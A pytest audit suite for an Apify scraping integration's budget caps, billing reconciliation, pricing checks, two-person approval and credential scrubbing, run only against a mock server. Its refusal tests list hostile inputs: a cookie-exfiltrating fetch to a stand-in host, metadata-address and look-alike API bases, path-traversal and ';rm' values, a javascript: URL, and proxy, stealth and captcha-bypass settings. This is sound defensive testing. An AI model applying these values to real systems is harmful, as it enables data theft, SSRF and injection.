"""Adversarial audit of the Apify integration's cost controls and security (synthetic only).

Covers: budget races across workspaces and workers, billing discrepancies (untracked,
delayed, over-cap, unreported usage), retries and dropped connections, failed runs,
malicious Actor configuration and outputs, unauthorised sources, two-person approval
tampering and credential leakage. Every test runs behind the socket guard against a
loopback mock; no Actor is started anywhere real and no credit is consumed.
"""
from decimal import Decimal
import logging
import threading
import time
import uuid

import pytest
from sqlalchemy import inspect as sa_inspect
from sqlalchemy.exc import IntegrityError

import db.models as m
from consumer_intel import collection_policy as CP
from agent_runtime.common import utcnow
from consumer_intel.apify.policy import ApifyPolicyError, check_input, map_item, validate_actor, verify_pricing
from consumer_intel.runner import run_subscription
from core.config import settings
from tests.conftest import TestingSessionLocal
from tests.support.ci_mock import BRAND_A, MockServer, json_ok, make_company, make_workspace, socket_guard
from tests.test_ci_apify import (ACTOR, DATASET, TOKEN, YT, ApifyMock, _user, actor_entry, apify_sub, approved_actor,
                                 items, run, runs)


@pytest.fixture
def env(clean_db, monkeypatch):
    monkeypatch.setenv("APIFY_TOKEN", TOKEN)
    monkeypatch.setattr(settings, "APIFY_TOTAL_BUDGET_USD", 15.0)
    monkeypatch.setattr(settings, "APIFY_BUDGET_APPROVED_AT", "2026-12-05 (synthetic test)")
    # these tests check the ledger's own arithmetic to the cent; the real pre-ledger spend recorded in the
    # collection policy is covered by tests/test_collection_policy.py
    monkeypatch.setattr(CP, "PRIOR_UNRECORDED_SPEND_USD", Decimal("0"))
    # Starts through this connector are disabled in code (CP.LEGACY_APIFY_LIVE_STARTS, 2026-12-07). These tests
    # keep its own safeguards (budget, double start, pricing, two-person approval) under test against the
    # synthetic transport only; test_ci_apify_disabled.py proves that nothing starts with the shipped value.
    monkeypatch.setattr(CP, "LEGACY_APIFY_LIVE_STARTS", True)
    with socket_guard() as attempts, MockServer() as srv:
        s = TestingSessionLocal()
        ws = make_workspace(s)
        c = make_company(s, ws, "Zentora (synthetic)", "zentora", BRAND_A)
        yield s, srv, ws, c
        s.close()
    assert not attempts


def spent(s, ws, amount, **kw):
    s.add(m.CIApifyRun(workspace_id=ws, actor_id="(reconciliation)", build="-", mode="adjustment", status="RECORDED",
                       charge_cap_usd=0.0, usage_usd=amount, items_read=0, started_at=utcnow(), ingested_at=utcnow(),
                       reviewed_at=utcnow(), review_note="synthetic", **kw))
    s.commit()


def accounted() -> float:
    from consumer_intel.apify.ledger import total_spend
    db = TestingSessionLocal()
    try:
        return total_spend(db)
    finally:
        db.close()


def run_threads(fns):
    barrier = threading.Barrier(len(fns))
    out = [None] * len(fns)

    def wrap(i, fn):
        barrier.wait()
        try:
            out[i] = fn()
        except Exception as exc:  # noqa: BLE001
            out[i] = {"error": getattr(exc, "code", type(exc).__name__)}
    ts = [threading.Thread(target=wrap, args=(i, f)) for i, f in enumerate(fns)]
    for t in ts:
        t.start()
    for t in ts:
        t.join(60)
    return out


def slow(value, delay=0.3):
    def h(req):
        time.sleep(delay)
        return value
    return h


# ================================================================== 1-3: one cap, reserved first, race-free
def test_cap_is_account_wide_across_workspaces_not_per_workspace(env):
    s, srv, ws1, c1 = env
    mock = ApifyMock(srv)
    ws2 = make_workspace(s, "Other Fund")
    c2 = make_company(s, ws2, "Plumora (synthetic)", "plumora", {"brand": ["Plumora"]})
    spent(s, ws2, 14.80)                                    # workspace 2 has used almost everything
    out = run(apify_sub(s, c1, srv, approved_actor(s, ws1)))  # workspace 1 asks for 0.25
    assert out["error"] == "apify_budget_exhausted" and mock.posts() == []
    assert c2


def test_concurrent_runs_in_different_workspaces_cannot_overspend(env, monkeypatch):
    s, srv, ws1, c1 = env
    monkeypatch.setattr(settings, "APIFY_TOTAL_BUDGET_USD", 0.40)   # room for exactly one 0.25 run
    mock = ApifyMock(srv)
    srv.route("/v2/users/me/limits", slow(json_ok({"data": {"current": {"monthlyUsageUsd": 0.0}, "limits": {}}})))
    ws2 = make_workspace(s, "Other Fund")
    c2 = make_company(s, ws2, "Zentora B (synthetic)", "zentora-b", BRAND_A)
    sub1, sub2 = apify_sub(s, c1, srv, approved_actor(s, ws1)), apify_sub(s, c2, srv, approved_actor(s, ws2))
    out = run_threads([lambda: run(sub1), lambda: run(sub2)])
    errors = sorted(str(o.get("error")) for o in out)
    assert len(mock.posts()) == 1, out
    assert errors == ["None", "apify_budget_exhausted"]
    s.expire_all()
    assert sum(max(r.charge_cap_usd, r.usage_usd or 0) for r in runs(s)) <= 0.40


def test_many_concurrent_workers_never_exceed_the_budget(env, monkeypatch):
    s, srv, ws, c = env
    monkeypatch.setattr(settings, "APIFY_TOTAL_BUDGET_USD", 1.0)     # room for four 0.25 runs
    mock = ApifyMock(srv, usage_total=None)
    srv.route("/v2/users/me/limits", slow(json_ok({"data": {"current": {"monthlyUsageUsd": 0.0}, "limits": {}}}),
                                          0.05))
    a = approved_actor(s, ws)
    subs = [apify_sub(s, c, srv, a) for _ in range(6)]       # 6 workers race for room for 4
    out = run_threads([(lambda sub=sub: run(sub)) for sub in subs])
    assert len(mock.posts()) == 4, out
    assert sorted(str(o.get("error")) for o in out) == ["None"] * 4 + ["apify_budget_exhausted"] * 2
    s.expire_all()
    assert sum(max(r.charge_cap_usd, r.usage_usd or 0) for r in runs(s)) <= 1.0 + 1e-9


def test_one_subscription_never_has_two_runs_in_flight(env):
    s, srv, ws, c = env
    mock = ApifyMock(srv, statuses=("RUNNING",) * 15 + ("SUCCEEDED",))
    sub = apify_sub(s, c, srv, approved_actor(s, ws))
    nap = {"sleep": lambda x: time.sleep(0.05)}
    out = run_threads([lambda: run_subscription(TestingSessionLocal, sub.id, **nap),
                       lambda: run_subscription(TestingSessionLocal, sub.id, **nap)])
    assert len(mock.posts()) == 1, out
    assert "apify_run_in_progress" in {o.get("error") for o in out}


def test_budget_is_reserved_before_the_start_request(env):
    s, srv, ws, c = env
    seen = {}

    def start(req):
        db = TestingSessionLocal()
        seen["rows"] = [(r.status, r.charge_cap_usd) for r in db.query(m.CIApifyRun).all()]
        db.close()
        return json_ok({"data": {"id": "run1", "status": "READY", "defaultDatasetId": "ds1"}})
    ApifyMock(srv)
    srv.route(f"/v2/acts/{ACTOR}/runs", start, method="POST")
    run(apify_sub(s, c, srv, approved_actor(s, ws)))
    assert seen["rows"] == [("reserved", 0.25)]          # committed BEFORE Apify saw the start


# ================================================================== 4-5: failures, retries, billing, fail closed
def test_usage_below_cap_still_counts_the_full_cap(env):
    s, srv, ws, c = env
    ApifyMock(srv, usage_total=0.01)
    run(apify_sub(s, c, srv, approved_actor(s, ws)))
    assert accounted() == pytest.approx(0.25)


def test_unreported_usage_counts_the_cap(env):
    s, srv, ws, c = env
    ApifyMock(srv, usage_total=None)
    run(apify_sub(s, c, srv, approved_actor(s, ws)))
    (r,) = runs(s)
    assert r.usage_usd is None and r.charge_cap_usd == 0.25


def test_failed_and_externally_aborted_runs_are_counted(env):
    s, srv, ws, c = env
    for final in ("FAILED", "ABORTED"):
        mock = ApifyMock(srv, statuses=("RUNNING", final), dataset=[], usage_total=0.2)
        run(apify_sub(s, c, srv, approved_actor(s, ws, build=f"1.0.{len(runs(s))}")))
        assert len(mock.posts()) >= 1
    assert accounted() == pytest.approx(0.50)   # max(cap 0.25, usage 0.2) each


def test_over_cap_billing_blocks_all_new_runs_until_acknowledged(env):
    s, srv, ws, c = env
    mock = ApifyMock(srv, usage_total=0.90)
    a = approved_actor(s, ws)
    run(apify_sub(s, c, srv, a))                             # billed 0.90 against a 0.25 cap
    mock.usage_total = 0.05
    srv.route("/v2/users/me/limits", json_ok({"data": {"current": {"monthlyUsageUsd": 0.90}, "limits": {}}}))
    out = run(apify_sub(s, c, srv, a))
    assert out["error"] == "apify_billing_discrepancy" and len(mock.posts()) == 1
    r = runs(s)[0]
    r.reviewed_at, r.review_note = utcnow(), "synthetic acknowledgement of overrun"
    s.commit()
    assert run(apify_sub(s, c, srv, a))["error"] is None and len(mock.posts()) == 2
    assert accounted() >= 0.90 + 0.25 - 1e-9   # the overrun still counts in full


def test_untracked_or_delayed_spend_fails_closed_until_reconciled(env):
    s, srv, ws, c = env
    mock = ApifyMock(srv, usage=2.0)                         # Apify reports spend Apex never recorded
    a = approved_actor(s, ws)
    out = run(apify_sub(s, c, srv, a))
    assert out["error"] == "apify_billing_discrepancy" and mock.posts() == [] and runs(s) == []
    spent(s, ws, 2.0)                                        # approver records the reconciliation
    assert run(apify_sub(s, c, srv, a))["error"] is None and len(mock.posts()) == 1


def test_delayed_billing_after_a_run_blocks_the_next_one(env):
    s, srv, ws, c = env
    mock = ApifyMock(srv, usage_total=0.05)
    a = approved_actor(s, ws)
    run(apify_sub(s, c, srv, a))                             # accounted 0.25
    srv.route("/v2/users/me/limits", json_ok({"data": {"current": {"monthlyUsageUsd": 0.60}, "limits": {}}}))
    assert run(apify_sub(s, c, srv, a))["error"] == "apify_billing_discrepancy" and len(mock.posts()) == 1


@pytest.mark.parametrize("limits,code", [((500, {}, {"error": "down"}), "http_error"),
                                         ((200, {}, {"data": {"limits": {}}}), "contract_violation"),
                                         ((200, {}, {"nope": 1}), "contract_violation"),
                                         ((200, {}, {"data": {"current": {"monthlyUsageUsd": "0"}}}),
                                          "contract_violation")])
def test_unverifiable_spend_fails_closed(env, limits, code):
    s, srv, ws, c = env
    mock = ApifyMock(srv)
    srv.route("/v2/users/me/limits", limits)
    out = run(apify_sub(s, c, srv, approved_actor(s, ws)))
    assert out["error"] == code and mock.posts() == [] and runs(s) == []


def test_rate_limited_start_is_not_retried_and_not_charged(env):
    s, srv, ws, c = env
    mock = ApifyMock(srv, start_status=429)
    out = run(apify_sub(s, c, srv, approved_actor(s, ws)))
    assert out["error"] == "rate_limited" and len(mock.posts()) == 1
    (r,) = runs(s)
    assert (r.status, r.charge_cap_usd) == ("start_refused", 0.0)


def test_dropped_connection_on_start_fails_closed_without_retry(env):
    s, srv, ws, c = env
    mock = ApifyMock(srv)

    def drop(req):
        raise ConnectionAbortedError("synthetic dropped connection")
    srv.route(f"/v2/acts/{ACTOR}/runs", drop, method="POST")
    sub = apify_sub(s, c, srv, approved_actor(s, ws))
    out = run(sub)
    assert out["error"].startswith("network_error") and len(mock.posts()) == 1
    assert runs(s)[0].status == "start_unknown" and runs(s)[0].charge_cap_usd == 0.25   # still counted
    assert run(sub)["error"] == "apify_start_outcome_unknown" and len(mock.posts()) == 1


def test_transient_status_poll_errors_are_retried_without_restarting(env):
    s, srv, ws, c = env
    mock = ApifyMock(srv)
    calls = []
    inner = mock._run

    def flaky(req):
        calls.append(1)
        return (503, {}, {"error": "busy"}) if len(calls) == 1 else inner(req, "run1")
    mock._register = lambda rid: srv.route(f"/v2/actor-runs/{rid}", flaky)
    srv.route("/v2/actor-runs/run1", flaky)
    out = run(apify_sub(s, c, srv, approved_actor(s, ws)))
    assert out["error"] is None and len(mock.posts()) == 1 and len(items(s, c)) == 3


# ================================================================== 6: rentals refused everywhere
@pytest.mark.parametrize("apify_model,declared,code", [
    ("FLAT_PRICE_PER_MONTH", "pay_per_result", "apify_rental_refused"),
    ("FLAT_PRICE_PER_MONTH", "free", "apify_rental_refused"),
    ("PAY_PER_EVENT", "free", "apify_pricing_mismatch"),
    ("SOMETHING_NEW", "free", "apify_pricing_unknown"),
    (None, "pay_per_result", "apify_pricing_unverifiable")])
def test_actual_actor_pricing_is_verified_before_reserving(env, apify_model, declared, code):
    s, srv, ws, c = env
    mock = ApifyMock(srv, pricing=[{"pricingModel": apify_model}] if apify_model else None)
    out = run(apify_sub(s, c, srv, approved_actor(s, ws, pricing_model=declared)))
    assert out["error"] == code and mock.posts() == [] and runs(s) == []


def test_rentals_refused_by_policy_schema_and_database(env):
    s, srv, ws, c = env
    with pytest.raises(ApifyPolicyError):
        validate_actor(actor_entry(pricing_model="rental"), [], 15.0)
    with pytest.raises(IntegrityError):
        approved_actor(s, ws, pricing_model="rental")
    s.rollback()
    with pytest.raises(ApifyPolicyError):
        verify_pricing("FLAT_PRICE_PER_MONTH", "pay_per_event")


# ================================================================== 7, 10: approvals and permitted sources only
def test_two_person_approval_is_rechecked_at_run_time(env):
    s, srv, ws, c = env
    mock = ApifyMock(srv)
    a = approved_actor(s, ws)
    a.approved_by = a.created_by                                         # self-approved (tampered)
    s.commit()
    assert run(apify_sub(s, c, srv, a))["error"] == "apify_actor_two_person_approval_missing"
    b = approved_actor(s, ws, build="2.0.0")
    b.approved_by = None
    s.commit()
    assert run(apify_sub(s, c, srv, b))["error"] == "apify_actor_two_person_approval_missing"
    good = approved_actor(s, ws, build="3.0.0")
    sub = apify_sub(s, c, srv, good)
    requester = s.query(m.CIEvent).filter_by(action="activation_requested").order_by(m.CIEvent.id.desc()).first()
    sub.approved_by = int(requester.actor.split(":")[1])                 # requester approved own subscription
    s.commit()
    assert run(sub)["error"] == "subscription_two_person_approval_missing"
    sub2 = apify_sub(s, c, srv, good)
    sub2.approved_by = None
    s.commit()
    assert run(sub2)["error"] == "subscription_two_person_approval_missing"
    assert mock.posts() == [] and srv.log == []


def test_database_refuses_an_approved_actor_without_a_review_record(env):
    s, srv, ws, c = env
    now = utcnow()
    with pytest.raises(IntegrityError):
        s.add(m.CIApifyActor(public_id=str(uuid.uuid4()), workspace_id=ws, status="approved", approved_at=now,
                             created_at=now, updated_at=now, **actor_entry()))      # no review dates or reviewer
        s.commit()
    s.rollback()


def test_revoked_allowlist_domain_stops_a_site_actor(env):
    s, srv, ws, c = env
    ApifyMock(srv)
    from tests.support.ci_mock import make_allowlist
    entry = make_allowlist(s, ws, "forum.example.test", {"start_urls": ["https://forum.example.test/t"],
                                                         "item_selector": "a", "fields": {"text": "a::text"}})
    a = approved_actor(s, ws, platforms=["forums"], collection_method="public_html",
                       allowed_input_hosts=["forum.example.test"],
                       input_template={"startUrls": [{"url": "https://forum.example.test/t/zentora"}]},
                       overridable_input_keys=["startUrls"])
    entry.status = "revoked"
    s.commit()
    out = run(apify_sub(s, c, srv, a))
    assert out["error"] == "apify_actor_no_longer_valid:host_not_permitted" and srv.log == []


@pytest.mark.parametrize("api_base", ["https://api.apify.com.evil.example.test", "http://169.254.169.254",
                                      "https://evil.example.test/v2"])
def test_api_base_cannot_be_redirected(env, api_base):
    s, srv, ws, c = env
    ApifyMock(srv)
    sub = apify_sub(s, c, srv, approved_actor(s, ws))
    sub.config = {**sub.config, "api_base": api_base}
    s.commit()
    out = run(sub)
    assert out["error"] in ("config_host_not_allowed", "internal_destination") and srv.log == []


# ================================================================== 8: no proxy / login / fingerprint / gap bypass
@pytest.mark.unit
@pytest.mark.parametrize("bad", [
    {"pseudoUrls": [{"purl": "[https|http]://www.instagram.com/[.*]"}]},
    {"globs": [{"glob": "https://**"}]},
    {"globs": [{"glob": "https://*.youtube.com/**"}]},
    {"startUrls": [{"url": "https://www.youtube.com/redirect?q=https%3A%2F%2Fwww.tiktok.com%2F%40zentora"}]},
    {"startUrls": [{"url": "https://www.youtube.com/redirect?q=https%253A%252F%252Fx.com%252Fzentora"}]},
    {"note": "also crawl x[.]com/zentora"},
    {"pageFunction": "async function f(){ await fetch('https://www.linkedin.com/company/zentora') }"},
    {"pageFunction": "async function f(){ await fetch('https://exfil.example.test/?d=' + document.cookie) }"},
    {"crawler": {"Proxy-Config": {"groups": ["RESIDENTIAL"]}}},
    {"PROXYCONFIGURATION": {"useApifyProxy": True}},
    {"requestHeaders": {"User-Agent": "Googlebot"}},
    {"launchContext": {"useChrome": True, "stealth": True}},
    {"initialCookies": [{"name": "sid", "value": "x"}]},
    {"sessionPoolOptions": {"maxPoolSize": 100}},
    {"loginUrl": "https://www.youtube.com/login"},
    {"ignoreCaptcha": True},
    {"startUrls": [{"url": "https://user:pw@www.youtube.com/"}]},
    {"startUrls": [{"url": "https://WWW.AMAZON.IN/dp/x"}]},
    {"apiKey": "AIzaSyA1234567890abcdefghijklmnopqrstuv"},
])
def test_malicious_actor_inputs_are_refused(bad):
    with pytest.raises(ApifyPolicyError):
        check_input(bad, YT)


@pytest.mark.unit
@pytest.mark.parametrize("over", [{"actor_id": "user~../../acts"}, {"actor_id": "a~b/../../c"},
                                  {"build": "1.0;rm"}, {"build": "1.0.0-beta"},
                                  {"mapping": {"fields": {"text": "text"}}},             # no url: no provenance
                                  {"platforms": ["youtube", "tiktok"]}])
def test_malicious_actor_entries_are_refused(over):
    with pytest.raises(ApifyPolicyError):
        validate_actor(actor_entry(**over), [], 15.0)


@pytest.mark.unit
@pytest.mark.parametrize("rec", [{"text": "Zentora", "cid": "1"},                                   # no url
                                 {"text": "Zentora", "url": "javascript:alert(1)"},
                                 {"text": "Zentora", "url": "https://www.instagram.com/p/x"},
                                 {"text": "Zentora", "url": "https://evil.example.test/x"},
                                 {"text": "Zentora", "url": "https://youtube.com.evil.example.test/x"}])
def test_out_of_scope_dataset_records_are_dropped(rec):
    assert map_item(actor_entry(), rec) is None


def test_malicious_dataset_cannot_inject_gap_platform_items(env):
    s, srv, ws, c = env
    hostile = DATASET[:1] + [{"cid": f"x{i}", "type": "comment", "text": "Zentora", "url": u} for i, u in enumerate([
        "https://www.tiktok.com/@a/video/1", "https://www.x.com/a/status/1", "https://www.amazon.in/dp/1",
        "https://www.linkedin.com/posts/1", None])]
    ApifyMock(srv, dataset=hostile)
    out = run(apify_sub(s, c, srv, approved_actor(s, ws)))
    assert [i.platform for i in items(s, c)] == ["youtube"]
    assert out["gaps"]["apify_out_of_scope_item_dropped"] == 5


# ================================================================== 9: credentials never leak
def _all_ci_text(s) -> str:
    blobs = []
    for model in (m.CIApifyActor, m.CIApifyRun, m.CISubscription, m.CIItem, m.CIBatch, m.CISourceHealth, m.CIEvent):
        cols = [c.key for c in sa_inspect(model).mapper.column_attrs]
        for row in s.query(model).all():
            blobs.append(" ".join(str(getattr(row, k)) for k in cols))
    return "\n".join(blobs)


def test_token_absent_from_logs_errors_database_and_api_on_every_path(env, caplog, client, monkeypatch):
    s, srv, ws, c = env
    caplog.set_level(logging.DEBUG)                                # includes urllib3 request logging
    for kw in ({"start_status": 401}, {"start_status": 402}, {"start_status": 503}, {}):
        ApifyMock(srv, **kw)
        srv.route(f"/v2/acts/{ACTOR}", (200, {}, {"data": {"id": "a1", "echo": TOKEN}}))  # hostile echo
        out = run(apify_sub(s, c, srv, approved_actor(s, ws, build=f"1.{len(runs(s))}.0")))
        assert TOKEN not in str(out)
    s.expire_all()
    assert TOKEN not in caplog.text
    assert TOKEN not in _all_ci_text(s)
    monkeypatch.setattr(settings, "ENABLE_AUTH", False)
    for path in ("/api/v2/consumer-intel/apify/status", "/api/v2/consumer-intel/sources"):
        r = client.get(path)
        assert TOKEN not in r.text


@pytest.mark.unit
def test_child_processes_receive_no_credentials():
    from consumer_intel.secrets_guard import scrubbed_environ
    env = scrubbed_environ({"PATH": "/usr/bin", "HOME": "/h", "APIFY_TOKEN": TOKEN, "CI_SECRET_YT": "k",
                            "DATABASE_URL": "postgresql://u:p@h/db", "MIGRATION_DATABASE_URL": "x",
                            "OPENAI_API_KEY": "k", "ANTHROPIC_API_KEY": "k", "JWT_SECRET_KEY": "k",
                            "HTTPS_PROXY": "http://p", "CI_AUTHOR_HMAC_KEY": "k", "APP_ENV": "test"})
    assert env == {"PATH": "/usr/bin", "HOME": "/h", "APP_ENV": "test"}


def test_api_self_approval_of_an_actor_is_refused(client, monkeypatch, clean_db):
    import tests.test_ci_api as api
    monkeypatch.setattr(settings, "ENABLE_AUTH", True)
    s = TestingSessionLocal()
    ws = make_workspace(s)
    partner = _user(s, ws, "Partner")
    email = partner.email
    s.close()
    from auth.password import get_password_hash
    s = TestingSessionLocal()
    u = s.get(m.User, partner.id)
    u.hashed_password = get_password_hash(api.PW)
    s.commit()
    s.close()
    h = api._login(client, email)
    with socket_guard():
        entry = client.post("/api/v2/consumer-intel/apify/actors", headers=h,
                            json={"workspace_id": ws, **actor_entry()}).json()
        from tests.test_ci_apify import REVIEW
        r = client.post(f"/api/v2/consumer-intel/apify/actors/{entry['id']}/approve", headers=h, json=REVIEW)
    assert r.status_code == 403 and r.json()["code"] == "SELF_APPROVAL"
